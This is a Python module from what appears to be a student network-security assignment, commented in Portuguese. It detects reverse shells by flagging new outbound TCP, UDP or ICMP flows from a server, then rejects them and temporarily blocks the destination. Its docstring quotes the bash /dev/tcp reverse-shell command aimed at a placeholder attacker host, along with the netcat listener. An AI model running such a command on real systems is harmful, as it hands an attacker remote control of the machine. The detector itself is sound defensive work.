"""Detetor de Reverse Shell (TP2 Task 4).

O ataque: o atacante injeta no telnet (session hijacking) o comando
    /bin/bash -i > /dev/tcp/<atacante>/9090 0<&1 2>&1
e é o SERVIDOR que abre a ligação para o netcat do atacante (`nc -lvp 9090`).

Indicador: um fluxo novo iniciado a partir da rede interna para fora. O servidor só
responde a ligações que vêm de fora; nunca começa uma, exceto o que está em
SAIDA_PERMITIDA (o `ping 1.2.3.4` do teste de Sniff-and-then-Spoof).
"Fluxo novo" é:
  - TCP com SYN sem ACK (pedido de ligação);
  - qualquer UDP (o servidor não tem serviços UDP, por isso nunca está a responder;
    apanha a variante `/dev/udp/...`, que uma regra só sobre SYN deixava passar);
  - ICMP echo request (ping). As mensagens de erro ICMP são respostas: não contam.

Resposta:
  - reject: o IP de origem é o do nosso servidor e não pode ser forjado de fora, por isso
    não há backscatter; o bash falha logo, em vez de ficar à espera do timeout;
  - temp block do IP de destino (o atacante) durante RSHELL_BLOCK_DUR segundos;
  - evento de deteção com severidade crítica: se isto acontece, o servidor já executou
    um comando do atacante.
"""
import time

from scapy.all import ICMP, TCP, UDP

from acoes import bloquear
from config import RSHELL_BLOCK_DUR, SAIDA_PERMITIDA
from eventos import registar

ATAQUE = "Reverse Shell"

# Destino -> {"desde": monotonic do primeiro alerta, "tentativas": n}.
# Serve para escrever UM evento de deteção por destino em cada RSHELL_BLOCK_DUR
# segundos: uma shell por UDP manda um pacote por linha e enchia o Loki de alertas.
# Uma entrada por destino já visto: são poucos (um por comando injetado), não é preciso limpar.
alertas = {}


def fluxo_novo(ip):
    """Devolve (proto, porta_destino) se o pacote começa um fluxo novo; senão None."""
    if ip.haslayer(TCP):
        flags = str(ip[TCP].flags)
        if "S" in flags and "A" not in flags:
            return ("tcp", ip[TCP].dport)
        return None   # resto do TCP: respostas ou ligações já existentes (trata a política)
    if ip.haslayer(UDP):
        return ("udp", ip[UDP].dport)
    if ip.haslayer(ICMP) and ip[ICMP].type == 8:   # echo request
        return ("icmp", None)
    return None


def analisar(pkt, ip, t):
    if t["direction"] != "saida":
        return None   # só interessa o tráfego que sai da rede interna

    fluxo = fluxo_novo(ip)
    if fluxo is None:
        return None
    proto, dport = fluxo
    if (proto, ip.dst, dport) in SAIDA_PERMITIDA:
        return None   # exceção da whitelist: decide a política (ex.: ping 1.2.3.4)

    # Um evento de deteção por destino e por janela; as tentativas seguintes só são contadas.
    agora_m = time.monotonic()
    a = alertas.get(ip.dst)
    if a is None or agora_m - a["desde"] > RSHELL_BLOCK_DUR:
        a = alertas[ip.dst] = {"desde": agora_m, "tentativas": 0}
        registar("detection", f"possível reverse shell: o servidor tentou abrir {proto} para {ip.dst}",
                 attack=ATAQUE, traffic=t, severity="crítico", outcome="Stopped",
                 counters={"tentativas": 1, "janela_s": RSHELL_BLOCK_DUR})
    a["tentativas"] += 1

    # Bloquear o destino: o atacante deixa de chegar ao servidor (incluindo a sessão
    # telnet que usou para injetar o comando). Repetir só prolonga o bloqueio.
    bloquear("ip", ip.dst, RSHELL_BLOCK_DUR, "destino de uma reverse shell",
             attack=ATAQUE, severity="crítico",
             counters={"tentativas": a["tentativas"]})

    return ("reject", "ligação nova a partir do servidor (possível reverse shell)", "crítico", ATAQUE)

